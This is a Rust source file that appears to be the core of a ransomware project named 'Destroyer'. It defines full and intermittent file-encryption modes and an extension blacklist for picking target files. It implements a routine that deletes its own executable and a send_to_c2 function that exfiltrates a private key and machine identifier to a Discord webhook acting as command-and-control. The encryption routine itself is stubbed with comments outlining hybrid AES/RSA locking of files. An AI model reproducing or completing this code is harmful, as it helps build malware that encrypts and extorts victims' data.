// #![windows_subsystem = "windows"] // Uncomment to link as a GUI-subsystem PE (no console window)

mod c2;
mod pkg;
use c2::discord::DiscordWebhook;
use destroyer::c2::discord;
use fluxencrypt::{env, keys::private_key};
use rand;
use std::{fs, os::unix::process, path::{Path, PathBuf}, process::exit};
// use fluxencrypt::{Config, HybridCipher, env};
// use fluxencrypt::keys::{KeyPair, private_key, public_key};

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub enum EncryptionMode {
    Full,               // Encrypt the entire file.
    PartialSmallChunks, // Partial (intermittent) encryption using small chunks.
    PartialLargeChunks, // Partial (intermittent) encryption using large chunks.
}

struct Destroyer {
    public_key: String,
    black_list_extensions: Vec<String>,
    encrypted_key_path: PathBuf,
}

impl Destroyer {
    fn new(public_key: String, encrypted_key_path: PathBuf) -> Result<Destroyer, String> {
        Ok(Destroyer {
            public_key,
            black_list_extensions: pkg::black_list(),
            encrypted_key_path,
        })
    }

    fn already_effected() -> bool {
        false
    }

    fn self_removing() -> Result<(), String> {
        let current_exe = std::env::current_exe().map_err(|e| format!("Cannot find current executable: {e}"))?;
        std::fs::remove_file(&current_exe).map_err(|e| format!("Cannot remove executable: {e}"))?;
        std::process::exit(1);
    }

    fn should_encrypt(path: &Path, blacklist: &[String]) -> bool {
        let Some(ext) = path.extension().and_then(|e| e.to_str()) else {
            return true; // no extension → treat as data file (optional)
        };
        let ext = format!(".{}", ext.to_lowercase());
        !blacklist.iter().any(|b| b == &ext)
    }

    fn encrypt(&self) -> Result<(), String> {
        // let files = pkg::discover_files();
        // let targets: Vec<_> = files
        //     .into_iter()
        //     .filter(|p| Destroyer::should_encrypt(p, &self.black_list_extensions))
        //     .collect();

        // for path in targets {
        //     // hybrid: generate AES key, encrypt file, wrap AES key with RSA public key
        //     // append wrapped key to file or store in metadata
        // }
        Ok(())
    }

    fn send_to_c2(
        private_key: String,
        machine_identifier: String,
        encrypted_key_fingerprint: String
    ) -> Result<(), String> {
        let url = std::env::var("DISCORD_WEBHOOK")
            .map_err(|_| "DISCORD_WEBHOOK not set in .env".to_string())?;

        let webhook = DiscordWebhook::new(
            url,
            private_key,
            machine_identifier,
            encrypted_key_fingerprint,
        )?;

        webhook.send()?;
        Ok(())
    }
}

#[tokio::main]
async fn main() -> Result<(), String> {
    dotenvy::dotenv().ok();

    tokio::time::sleep(std::time::Duration::from_secs(5)).await;
    Ok(())
}
